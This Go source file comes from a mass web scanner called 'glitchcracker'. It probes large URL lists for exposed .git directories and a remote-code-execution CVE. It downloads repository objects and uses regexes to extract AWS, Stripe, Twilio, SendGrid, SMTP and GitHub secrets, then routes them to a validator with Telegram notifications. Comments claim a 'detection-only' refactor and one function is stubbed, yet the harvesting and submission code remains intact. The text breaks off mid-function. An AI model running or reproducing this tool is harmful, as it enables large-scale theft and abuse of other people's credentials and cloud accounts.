package keyfinder

import (
	"compress/zlib"
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"runtime/debug"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"glitchcracker/models"
	"glitchcracker/telegram"
	"glitchcracker/validator"
)



const (
	scanLogFile      = "scanlog.txt"
	bannedScriptURL  = "https://cdn.intergient.com/ramp_core.js"
	maxFileSizeBytes = 262144000 // 250MB
)

const (
	memoryLimitPct  = 85.0  // hard cap: pause work above this %
	memoryWarnPct   = 75.0  // soft cap: start GC above this %
	memoryCheckSec  = 2     // how often to check memory
)

// KeyFinder is the main scraping engine
type KeyFinder struct {
	settings        *models.AppSettings
	telegram        *telegram.Service
	validator       *validator.Service
	client          *http.Client
	semaphore       chan struct{}
	processedUrls   sync.Map
	uniqueHits      sync.Map
	akiaToUrlMap    sync.Map // AKIA → first URL that found it (cross-domain dedup, same as C#)
	validResults    []*models.ScrapingResult
	resultsMu       sync.Mutex
	totalUrls       int64
	processedCount  int64
	isScanning      int32
	memoryPressure  int32  // 1 = RAM > 85%, goroutines must wait
	scanStartTime   time.Time
	excludedUrls    map[string]bool
	excludedAkias   map[string]bool
	logMu           sync.Mutex
	hitFileMu       sync.Mutex // protects per-service hit file writes
	// unique key sets
	uniqueAwsKeys      sync.Map
	uniqueSendGridKeys sync.Map
	uniqueBrevoKeys    sync.Map
	uniqueSparkpostKeys sync.Map
	uniqueTwilioKeys   sync.Map
	uniqueMailgunKeys  sync.Map
	uniquePostmarkKeys sync.Map
	uniqueSmtpKeys     sync.Map
	uniqueEmailSmtpKeys sync.Map
	uniqueStripeKeys   sync.Map
}

// New creates a new KeyFinder
func New(settings *models.AppSettings, tg *telegram.Service, vld *validator.Service) *KeyFinder {
	// Silence Go's internal HTTP logger ("Unsolicited response on idle channel")
	log.SetOutput(io.Discard)

	concurrency := settings.KeyFinder.MaxConcurrentTasks
	if concurrency <= 0 {
		concurrency = 5000
	}
	if concurrency > 10000 {
		concurrency = 10000
	}
	timeout := settings.KeyFinder.HttpTimeoutSeconds
	if timeout <= 0 {
		timeout = 10
	}
	// Use DisableKeepAlives to avoid "Unsolicited response on idle HTTP channel"
	// and improve throughput with many short-lived connections
	transport := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		DialContext: (&net.Dialer{
			Timeout:   time.Duration(timeout) * time.Second,
			KeepAlive: 0, // disable TCP keepalive
		}).DialContext,
		MaxIdleConnsPerHost:   0,
		DisableKeepAlives:     true, // prevents "unsolicited response" spam
		DisableCompression:    false,
		ResponseHeaderTimeout: time.Duration(timeout) * time.Second,
		TLSHandshakeTimeout:   time.Duration(timeout) * time.Second,
		ForceAttemptHTTP2:     false,
	}
	client := &http.Client{
		Timeout:   time.Duration(timeout) * time.Second,
		Transport: transport,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 5 {
				return http.ErrUseLastResponse
			}
			return nil
		},
	}
	kf := &KeyFinder{
		settings:      settings,
		telegram:      tg,
		validator:     vld,
		client:        client,
		semaphore:     make(chan struct{}, concurrency),
		excludedUrls:  loadExclusions("excluded_urls.txt"),
		excludedAkias: loadExclusions("excluded_akias.txt"),
		scanStartTime: time.Now(),
	}
	cleanupOldGitDumps()
	return kf
}

// StartScraping processes a single .txt file of URLs
func (kf *KeyFinder) StartScraping(filePath string) error {
	if _, err := os.Stat(filePath); os.IsNotExist(err) {
		printRed("Fichier non trouvé: " + filePath)
		return fmt.Errorf("fichier non trouvé: %s", filePath)
	}

	info, _ := os.Stat(filePath)
	if info.Size() > maxFileSizeBytes {
		printYellow(fmt.Sprintf("Fichier dépasse 250 Mo. Division en 10 parties..."))
		divideFile(filePath, 10)
		return kf.processDividedFile(filePath)
	}
	return kf.processSingleFile(filePath)
}

func (kf *KeyFinder) processSingleFile(filePath string) error {
	urls, err := loadAndValidateURLs(filePath, kf.excludedUrls)
	if err != nil {
		return err
	}
	atomic.StoreInt64(&kf.processedCount, 0)
	atomic.StoreInt64(&kf.totalUrls, int64(len(urls)))
	kf.resultsMu.Lock()
	kf.validResults = nil
	kf.processedUrls = sync.Map{}
	kf.resultsMu.Unlock()

	printGreen(fmt.Sprintf("🚀 DÉMARRAGE DU SCAN"))
	printGreen(fmt.Sprintf("📊 Mode: %s", kf.settings.KeyFinder.Mode))
	printGreen(fmt.Sprintf("📄 Fichier: %s", filePath))
	printGreen(fmt.Sprintf("🔢 URLs: %d", len(urls)))

	kf.telegram.StartScan(filePath, len(urls))
	atomic.StoreInt32(&kf.isScanning, 1)

	kf.processURLsParallel(urls)

	atomic.StoreInt32(&kf.isScanning, 0)

	// Wait for ALL pending validations + Telegram sends to complete
	if kf.validator != nil {
		printCyan("⏳ Envoi des notifications Telegram en cours...")
		kf.validator.Drain()
	}

	kf.saveResults()
	kf.generateReport()
	_ = kf.telegram.SendFinalScanStats()
	kf.telegram.EndScan()
	return nil
}

func (kf *KeyFinder) processDividedFile(filePath string) error {
	var totalProcessed int64
	for part := 1; part <= 10; part++ {
		partFile := fmt.Sprintf("input_part%d.txt", part)
		if _, err := os.Stat(partFile); os.IsNotExist(err) {
			printRed("Fichier de partie manquant: " + partFile)
			continue
		}
		printYellow(fmt.Sprintf("Traitement de la partie %d/10: %s", part, partFile))
		urls, _ := loadAndValidateURLs(partFile, kf.excludedUrls)
		if len(urls) == 0 {
			continue
		}
		atomic.StoreInt64(&kf.totalUrls, int64(len(urls)))
		kf.resultsMu.Lock()
		kf.validResults = nil
		kf.processedUrls = sync.Map{}
		kf.resultsMu.Unlock()

		kf.telegram.StartScan(partFile, len(urls))
		atomic.StoreInt32(&kf.isScanning, 1)
		kf.processURLsParallel(urls)
		atomic.StoreInt32(&kf.isScanning, 0)

		totalProcessed += int64(len(urls))
		atomic.StoreInt64(&kf.processedCount, totalProcessed)

		// Wait for all pending Telegram notifications before printing final report
		if kf.validator != nil {
			printCyan("⏳ Envoi des notifications Telegram en cours...")
			kf.validator.Drain()
		}

		kf.saveResults()
		kf.generateReport()
		os.Remove(partFile)
		time.Sleep(time.Second)
	}
	return nil
}

// ─── URL processing ────────────────────────────────────────────────────────

func (kf *KeyFinder) processURLsParallel(urls []string) {
	isMass := kf.settings.KeyFinder.Mode == "Mass"
	total := int64(len(urls))
	if isMass {
		printYellow(fmt.Sprintf("⚡ MODE MASS activé — %d URLs", total))
	} else {
		printGreen(fmt.Sprintf("🚀 Mode DEEP activé — %d URLs", total))
	}

	// Worker pool size = semaphore capacity (NOT one goroutine per URL!)
	workerCount := cap(kf.semaphore)
	printCyan(fmt.Sprintf("🔧 Worker pool: %d goroutines fixes (RAM contrôlée)", workerCount))

	// Start memory monitor (enforces 85% RAM limit)
	startTime := time.Now()
	stopMemMon := make(chan struct{})
	go kf.memoryMonitor(stopMemMon)

	// Live progress ticker with RAM display
	stopTicker := make(chan struct{})
	go func() {
		ticker := time.NewTicker(3 * time.Second)
		defer ticker.Stop()
		for {
			select {
			case <-stopTicker:
				return
			case <-ticker.C:
				done := atomic.LoadInt64(&kf.processedCount)
				pct := float64(done) * 100.0 / float64(total)
				elapsed := time.Since(startTime)
				rate := float64(done) / elapsed.Seconds()
				var eta string
				if rate > 0 {
					remaining := float64(total-done) / rate
					d := time.Duration(remaining) * time.Second
					eta = fmt.Sprintf("%02d:%02d:%02d", int(d.Hours()), int(d.Minutes())%60, int(d.Seconds())%60)
				} else {
					eta = "..."
				}
				kf.resultsMu.Lock()
				hits := len(kf.validResults)
				kf.resultsMu.Unlock()
				ramPct := getSystemMemoryPct()
				ramColor := "\033[32m" // green
				if ramPct > memoryLimitPct {
					ramColor = "\033[31m" // red
				} else if ramPct > memoryWarnPct {
					ramColor = "\033[33m" // yellow
				}
				fmt.Printf("\r\033[K\033[36m[%s] \033[32m%d\033[0m/\033[33m%d\033[0m (%.1f%%) | \033[32m%.0f URL/s\033[0m | ETA: \033[33m%s\033[0m | 🎯 \033[32m%d\033[0m | RAM: %s%.0f%%\033[0m",
					time.Now().Format("15:04:05"), done, total, pct, rate, eta, hits, ramColor, ramPct)

				// Push live stats to Telegram
				if kf.telegram != nil {
					remaining := int(total - done)
					kf.telegram.UpdateScanProgress(int(done), remaining)
					awsH, sgH, bvH, smH, twH, mgH, pmH, spH, stH := kf.countHitsByType()
					kf.telegram.UpdateScanHits(awsH, sgH, bvH, smH, twH, mgH, pmH, spH, stH)
				}
			}
		}
	}()

	// ═══ WORKER POOL PATTERN ═══
	// Feed URLs through a channel — only workerCount goroutines exist at any time.
	// This prevents the 11.6M goroutine explosion that caused the OOM kill.
	urlCh := make(chan string, workerCount*2) // small buffer to keep workers fed

	var wg sync.WaitGroup
	for i := 0; i < workerCount; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for u := range urlCh {
				// Memory backpressure: pause if RAM > 85%
				kf.waitForMemoryRelief()

				// Process the URL directly in the worker goroutine.
				// DO NOT spawn a sub-goroutine with timeout — that creates orphaned
				// goroutines that find hits AFTER Drain() has returned, losing them.
				// The worker pool itself provides concurrency control.
				kf.processURL(u)
				atomic.AddInt64(&kf.processedCount, 1)
			}
		}()
	}

	// Feed URLs into the channel (this blocks when channel is full = backpressure)
	for _, rawURL := range urls {
		urlCh <- rawURL
	}
	close(urlCh) // signal workers to exit when done

	wg.Wait()
	close(stopTicker)
	close(stopMemMon)

	elapsed := time.Since(startTime)
	rate := float64(total) / elapsed.Seconds()
	kf.resultsMu.Lock()
	hits := len(kf.validResults)
	kf.resultsMu.Unlock()
	fmt.Printf("\r\033[K")
	printGreen(fmt.Sprintf("✅ Terminé: %d URLs en %s | %.0f URL/s | 🎯 %d hits", total, elapsed.Round(time.Second), rate, hits))
}


func (kf *KeyFinder) processURL(rawURL string) {
	if _, loaded := kf.processedUrls.LoadOrStore(rawURL, struct{}{}); loaded {
		return
	}

	// Retry logic (2 attempts like C#)
	var pageContent, finalURL string
	for attempt := 0; attempt < 2; attempt++ {
		pageContent, finalURL = kf.fetchMainPage(rawURL)
		if pageContent != "" {
			break
		}
		if attempt == 0 {
			time.Sleep(time.Second)
		}
	}
	if pageContent == "" {
		return
	}

	// Detection-only: look for indicator strings in the main page response.
	// We intentionally do NOT extract secret values.
	if matched, needle := safeContainsAny(pageContent, detectionIndicators); matched {
		printTimestamp("\033[90m[DETECT]\033[0m indicators present at \033[36m%s\033[0m (%s)", finalURL, needle)
		kf.safeAppendVulnFinding("main_page_indicators", finalURL, "main-page", "indicator="+needle)
	}

	// Run Git/JS/Paths/RCE in parallel for speed
	var wg sync.WaitGroup
	if kf.settings.KeyFinder.EnableGIT {
		wg.Add(1)
		go func() { defer wg.Done(); kf.dumpAndProcessGitRepo(finalURL) }()
	}
	if kf.settings.KeyFinder.EnableJS {
		wg.Add(1)
		go func() { defer wg.Done(); kf.crawlJavaScript(pageContent, finalURL) }()
	}
	if kf.settings.KeyFinder.EnablePaths {
		wg.Add(1)
		go func() { defer wg.Done(); kf.scanPaths(finalURL) }()
	}
	if kf.settings.KeyFinder.EnableRCE {
		wg.Add(1)
		go func() { defer wg.Done(); kf.checkReact2ShellCVE(finalURL) }()
	}
	wg.Wait()
}

// fetchMainPage tries HTTPS then HTTP, returns (content, finalURL)
func (kf *KeyFinder) fetchMainPage(rawURL string) (string, string) {
	for _, tryURL := range kf.urlVariants(rawURL) {
		content, ok := kf.doFetch(tryURL)
		if ok {
			return content, tryURL
		}
	}
	return "", ""
}

// urlVariants returns HTTPS + HTTP variants to try
func (kf *KeyFinder) urlVariants(rawURL string) []string {
	if strings.HasPrefix(rawURL, "https://") {
		return []string{rawURL, "http://" + strings.TrimPrefix(rawURL, "https://")}
	}
	return []string{rawURL}
}

func (kf *KeyFinder) doFetch(rawURL string) (string, bool) {
	req, err := http.NewRequest("GET", rawURL, nil)
	if err != nil {
		return "", false
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
	req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
	req.Header.Set("Accept-Language", "en-US,en;q=0.5")
	req.Header.Set("Connection", "close")

	resp, err := kf.client.Do(req)
	if err != nil {
		if isNetworkError(err) {
			kf.logError(rawURL + " - " + err.Error())
		}
		return "", false
	}
	defer resp.Body.Close()

	if resp.StatusCode == 429 || resp.StatusCode == 503 {
		kf.logError(fmt.Sprintf("%s - Rate limit (%d)", rawURL, resp.StatusCode))
		return "", false
	}
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		kf.logError(fmt.Sprintf("%s - HTTP %d", rawURL, resp.StatusCode))
		return "", false
	}

	body, err := io.ReadAll(io.LimitReader(resp.Body, 10*1024*1024))
	if err != nil || len(body) == 0 {
		return "", false
	}
	return string(body), true
}

// ─── Paths scan ────────────────────────────────────────────────────────────

func (kf *KeyFinder) scanPaths(baseURL string) {
	// Delegates to detection-only implementation.
	kf.scanPathsSafe(baseURL)
}

// ─── JavaScript crawl ──────────────────────────────────────────────────────

func (kf *KeyFinder) crawlJavaScript(htmlContent, baseURL string) {
	// Delegates to detection-only implementation.
	kf.crawlJavaScriptSafe(htmlContent, baseURL)
}

// ─── Git dump ──────────────────────────────────────────────────────────────

func (kf *KeyFinder) dumpAndProcessGitRepo(baseURL string) {
	// Delegates to detection-only implementation.
	kf.detectGitExposureSafe(baseURL)
}

func (kf *KeyFinder) checkGitRepository(baseURL string, timeout time.Duration) bool {
	paths := []string{"/.git/config", "/.git/HEAD", "/.git/"}
	for _, p := range paths {
		content, ok := kf.fetchWithTimeout(baseURL+p, timeout)
		if !ok {
			continue
		}
		if strings.HasSuffix(p, "/config") && strings.Contains(content, "[core]") {
			printTimestamp("\033[33m[GIT]\033[0m Found exposed .git at \033[36m%s\033[0m", baseURL)
			return true
		}
		if strings.HasSuffix(p, "/HEAD") && (strings.HasPrefix(content, "ref:") || isValidSHA(strings.TrimSpace(content))) {
			printTimestamp("\033[33m[GIT]\033[0m Found exposed .git at \033[36m%s\033[0m", baseURL)
			return true
		}
		if strings.HasSuffix(p, "/.git/") && (strings.Contains(content, "HEAD") || strings.Contains(content, "config")) {
			printTimestamp("\033[33m[GIT]\033[0m Found exposed .git at \033[36m%s\033[0m", baseURL)
			return true
		}
	}
	return false
}

func (kf *KeyFinder) downloadGitRepoMass(baseURL, tempDir string) []string {
	essentials := []string{".git/HEAD", ".git/config", ".git/logs/HEAD", ".git/refs/heads/master", ".git/refs/heads/main"}
	var downloaded []string
	for _, fp := range essentials {
		content, ok := kf.fetchWithTimeout(baseURL+"/"+fp, 5*time.Second)
		if !ok {
			continue
		}
		localPath := filepath.Join(tempDir, filepath.FromSlash(fp))
		os.MkdirAll(filepath.Dir(localPath), 0755)
		if err := os.WriteFile(localPath, []byte(content), 0644); err == nil {
			downloaded = append(downloaded, localPath)
		}
	}
	return downloaded
}

func (kf *KeyFinder) downloadGitRepoDeep(baseURL, tempDir string) []string {
	queue := []string{
		".git/HEAD", ".git/config", ".git/description", ".git/FETCH_HEAD", ".git/ORIG_HEAD",
		".git/packed-refs", ".git/info/refs", ".git/info/exclude", ".git/objects/info/packs",
		".git/logs/HEAD", ".git/logs/refs/heads/master", ".git/logs/refs/heads/main",
		".git/logs/refs/remotes/origin/HEAD", ".git/logs/refs/remotes/origin/master",
		".git/logs/refs/remotes/origin/main", ".git/refs/heads/master", ".git/refs/heads/main",
		".git/refs/remotes/origin/HEAD", ".git/refs/remotes/origin/master", ".git/refs/remotes/origin/main",
	}
	processed := make(map[string]bool)
	var downloaded []string
	maxDownloads := 10000

	for len(queue) > 0 && len(downloaded) < maxDownloads {
		fp := queue[0]
		queue = queue[1:]
		if processed[fp] {
			continue
		}
		processed[fp] = true

		content, ok := kf.fetchWithTimeout(baseURL+"/"+fp, 20*time.Second)
		if !ok {
			continue
		}
		localPath := filepath.Join(tempDir, filepath.FromSlash(fp))
		os.MkdirAll(filepath.Dir(localPath), 0755)
		if err := os.WriteFile(localPath, []byte(content), 0644); err != nil {
			continue
		}
		downloaded = append(downloaded, localPath)

		if len(content) >= 100*1024*1024 {
			continue
		}
		// Extract more refs and SHAs
		added := 0
		for _, ref := range extractGitRefs(content) {
			if !processed[ref] && added < 50 {
				queue = append(queue, ref)
				added++
			}
		}
		for _, sha := range extractSHAs(content) {
			if isValidSHA(sha) && added < 75 {
				obj := ".git/objects/" + sha[:2] + "/" + sha[2:]
				if !processed[obj] {
					queue = append(queue, obj)
					added++
				}
			}
		}
	}
	return downloaded
}

func (kf *KeyFinder) processGitFiles(files []string, originalURL, tempDir string) {
	for _, fp := range files {
		data, err := os.ReadFile(fp)
		if err != nil {
			continue
		}
		content := string(data)
		if strings.TrimSpace(content) == "" {
			continue
		}
		// Try to decompress git objects
		if strings.Contains(fp, "objects") && !strings.HasSuffix(fp, ".pack") && !strings.HasSuffix(fp, ".idx") {
			if dec := decompressGitObject(data); dec != "" {
				content = dec
			}
		}
		rel, _ := filepath.Rel(tempDir, fp)
		gitPath := "/.git/" + strings.ReplaceAll(rel, "\\", "/")
		results := kf.extractScrapingResults(content, originalURL, fp, gitPath)
		for _, r := range results {
			if !r.HasCredentials() || kf.excludedAkias[r.AKIA] {
				continue
			}
			key := fmt.Sprintf("%s|%s|%s|%s|%s|%s", r.Url, r.Path, r.AKIA, r.SecretKey, r.SendGridApiKey, r.BrevoApiKey)
			if _, loaded := kf.uniqueHits.LoadOrStore(key, struct{}{}); loaded {
				continue
			}
			r.Url = originalURL
			r.Path = gitPath
			r.DiscoveredAt = time.Now()
			kf.addResult(r)
		}
	}
}

// ─── Credential extraction ─────────────────────────────────────────────────

func (kf *KeyFinder) extractScrapingResults(content, sourceURL, filePath, path string) []*models.ScrapingResult {
	var results []*models.ScrapingResult
	opts := kf.settings

	// AWS AKIA
	akiaRe := regexp.MustCompile(`\b(AKIA[A-Z0-9]{16})\b`)
	akiaMatches := akiaRe.FindAllStringSubmatch(content, -1)
	for _, m := range akiaMatches {
		akia := m[1]
		if kf.excludedAkias[akia] {
			continue
		}
		secret := searchSecretKey(content, opts.KeyFinder.SecretKeywords)
		if secret == "" {
			continue
		}
		region := searchAWSRegion(content, opts.AWS.Regions)
		r := &models.ScrapingResult{
			Url: sourceURL, Path: path,
			AKIA:      akia,
			SecretKey: secret,
			Region:    region,
		}
		results = append(results, r)
	}

	// SendGrid
	for _, pat := range opts.SendGrid.ApiKeyPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		if m := re.FindString(content); m != "" {
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, SendGridApiKey: m})
		}
	}

	// Brevo
	for _, pat := range opts.Brevo.ApiKeyPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		if m := re.FindString(content); m != "" {
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, BrevoApiKey: m})
		}
	}

	// Postmark
	for _, pat := range opts.Postmark.ApiKeyPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		ms := re.FindStringSubmatch(content)
		if len(ms) > 1 {
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, PostmarkApiKey: ms[len(ms)-1]})
		}
	}

	// Twilio
	sid := searchTwilioSID(content, opts.Twilio.AccountSidPatterns)
	token := searchTwilioToken(content, opts.Twilio.AuthTokenPatterns)
	if sid != "" && token != "" {
		results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, TwilioAccountSid: sid, TwilioAuthToken: token})
	}

	// Mailgun
	for _, pat := range opts.Mailgun.ApiKeyPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		ms := re.FindStringSubmatch(content)
		if len(ms) > 1 {
			domain := searchMailgunDomain(content, opts.Mailgun.DomainPatterns)
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, MailgunApiKey: ms[1], MailgunDomain: domain})
		}
	}

	// SMTP — clean quotes, filter junk values
	hosts := searchPatternGroup1(content, opts.SMTP.MailHostPatterns)
	users := searchPatternGroup1(content, opts.SMTP.MailUsernamePatterns)
	passes := searchPatternGroup1(content, opts.SMTP.MailPasswordPatterns)
	froms := searchPatternGroup1(content, opts.SMTP.MailFromPatterns)
	if len(hosts) > 0 {
		host := cleanValue(hosts[0])
		user := ""
		if len(users) > 0 {
			user = cleanValue(users[0])
		}
		pass := ""
		if len(passes) > 0 {
			pass = cleanValue(passes[0])
		}
		from := ""
		if len(froms) > 0 {
			from = cleanValue(froms[0])
		}
		// Extract extra env fields inline (MAIL_PORT, MAIL_ENCRYPTION, MAIL_FROM_NAME)
		port := extractEnvValue(content, "MAIL_PORT")
		enc := extractEnvValue(content, "MAIL_ENCRYPTION")
		fromName := cleanValue(extractEnvValue(content, "MAIL_FROM_NAME"))

		// Don't save SMTP with junk password or no password
		if pass != "" && !isJunkValue(pass) && !isJunkValue(host) {
			results = append(results, &models.ScrapingResult{
				Url: sourceURL, Path: path,
				SmtpMailHost:       host,
				SmtpMailPort:       port,
				SmtpMailUsername:   user,
				SmtpMailPassword:   pass,
				SmtpMailFrom:       from,
				SmtpMailFromName:   fromName,
				SmtpMailEncryption: enc,
			})
		}
	}

	// Sparkpost
	for _, pat := range opts.Sparkpost.ApiKeyPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		if m := re.FindString(content); m != "" {
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, SparkpostApiKey: m})
		}
	}

	// Stripe
	for _, pat := range opts.Stripe.SecretKeyPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		if m := re.FindString(content); m != "" {
			pub := ""
			for _, pp := range opts.Stripe.PublishableKeyPatterns {
				pre, err2 := regexp.Compile(pp)
				if err2 == nil {
					if pm := pre.FindString(content); pm != "" {
						pub = pm
						break
					}
				}
			}
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, StripeSecretKey: m, StripePublishableKey: pub})
		}
	}

	// EmailSmtp — could be an AWS SES SMTP host, not an API key
	for _, pat := range opts.EmailSmtp.ApiKeyPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		if m := re.FindString(content); m != "" {
			m = cleanValue(m)
			if isJunkValue(m) {
				continue
			}
			// email-smtp.*.amazonaws.com is a host, not an API key — skip (will be caught by SMTP patterns)
			if strings.HasPrefix(m, "email-smtp.") && strings.Contains(m, "amazonaws.com") {
				continue
			}
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, EmailSmtpApiKey: m})
		}
	}

	// Tencent
	for _, pat := range opts.Tencent.AccessKeyPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		if m := re.FindString(content); m != "" {
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, TencentAccessKey: m})
		}
	}

	// GitHub
	for _, pat := range opts.GitHub.AccessTokenPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		if m := re.FindString(content); m != "" {
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, GitHubAccessToken: m})
		}
	}

	// XSMTP
	for _, pat := range opts.XSMTP.ApiKeyPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		if m := re.FindString(content); m != "" {
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, XSMTPApiKey: m})
		}
	}

	// MandrillApp
	for _, pat := range opts.MandrillApp.ApiKeyPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		if m := re.FindString(content); m != "" {
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, MandrillAppApiKey: m})
		}
	}

	// Mailersend
	for _, pat := range opts.Mailersend.ApiKeyPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		if m := re.FindString(content); m != "" {
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, MailersendApiKey: m})
		}
	}

	// NewMailgun
	for _, pat := range opts.NewMailgun.ApiKeyPatterns {
		re, err := regexp.Compile(pat)
		if err != nil {
			continue
		}
		if m := re.FindString(content); m != "" {
			results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, NewMailgunApiKey: m})
		}
	}

	// Twilio Encoded (base64 QUN/QUM patterns — same as C# SearchTwilioEncoded)
	for _, enc := range searchTwilioEncoded(content) {
		results = append(results, &models.ScrapingResult{Url: sourceURL, Path: path, TwilioEncoded: enc})
	}

	// Filter results with credentials and deduplicate
	var valid []*models.ScrapingResult
	seen := make(map[string]bool)
	for _, r := range results {
		if !r.HasCredentials() {
			continue
		}
		key := fmt.Sprintf("%s|%s|%s|%s|%s|%s|%s|%s", r.AKIA, r.SecretKey, r.SendGridApiKey, r.BrevoApiKey, r.TwilioAccountSid, r.SmtpMailHost, r.StripeSecretKey, r.MailgunApiKey)
		if seen[key] {
			continue
		}
		seen[key] = true
		valid = append(valid, r)
	}
	return valid
}

// ─── Result management ─────────────────────────────────────────────────────

func (kf *KeyFinder) addResult(r *models.ScrapingResult) {
	// Detection-only refactor:
	// We intentionally do not store, validate, print, or route extracted secrets.
	return
}

// submitSplitToValidator splits a result with multiple credentials into
// individual submissions so each service gets validated and notified separately.
func (kf *KeyFinder) submitSplitToValidator(r *models.ScrapingResult) {
	submitted := false

	// AWS
	if r.AKIA != "" && r.SecretKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, AKIA: r.AKIA, SecretKey: r.SecretKey, Region: r.Region, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	// SendGrid
	if r.SendGridApiKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, SendGridApiKey: r.SendGridApiKey, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	// Brevo
	if r.BrevoApiKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, BrevoApiKey: r.BrevoApiKey, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	// Mailgun
	if r.MailgunApiKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, MailgunApiKey: r.MailgunApiKey, MailgunDomain: r.MailgunDomain, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	if r.NewMailgunApiKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, NewMailgunApiKey: r.NewMailgunApiKey, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	// Postmark
	if r.PostmarkApiKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, PostmarkApiKey: r.PostmarkApiKey, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	// Sparkpost
	if r.SparkpostApiKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, SparkpostApiKey: r.SparkpostApiKey, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	// Twilio
	if r.TwilioAccountSid != "" && r.TwilioAuthToken != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, TwilioAccountSid: r.TwilioAccountSid, TwilioAuthToken: r.TwilioAuthToken, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	if r.TwilioEncoded != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, TwilioEncoded: r.TwilioEncoded, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	// SMTP
	if r.SmtpMailHost != "" {
		sub := &models.ScrapingResult{
			Url: r.Url, Path: r.Path,
			SmtpMailHost: r.SmtpMailHost, SmtpMailPort: r.SmtpMailPort,
			SmtpMailUsername: r.SmtpMailUsername, SmtpMailPassword: r.SmtpMailPassword,
			SmtpMailFrom: r.SmtpMailFrom, SmtpMailFromName: r.SmtpMailFromName,
			SmtpMailEncryption: r.SmtpMailEncryption, DiscoveredAt: r.DiscoveredAt,
		}
		kf.validator.Submit(sub)
		submitted = true
	}
	// Stripe
	if r.StripeSecretKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, StripeSecretKey: r.StripeSecretKey, StripePublishableKey: r.StripePublishableKey, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	// GitHub
	if r.GitHubAccessToken != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, GitHubAccessToken: r.GitHubAccessToken, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	// Minor services
	if r.MandrillAppApiKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, MandrillAppApiKey: r.MandrillAppApiKey, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	if r.XSMTPApiKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, XSMTPApiKey: r.XSMTPApiKey, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	if r.EmailSmtpApiKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, EmailSmtpApiKey: r.EmailSmtpApiKey, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
	if r.MailersendApiKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, MailersendApiKey: r.MailersendApiKey, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}
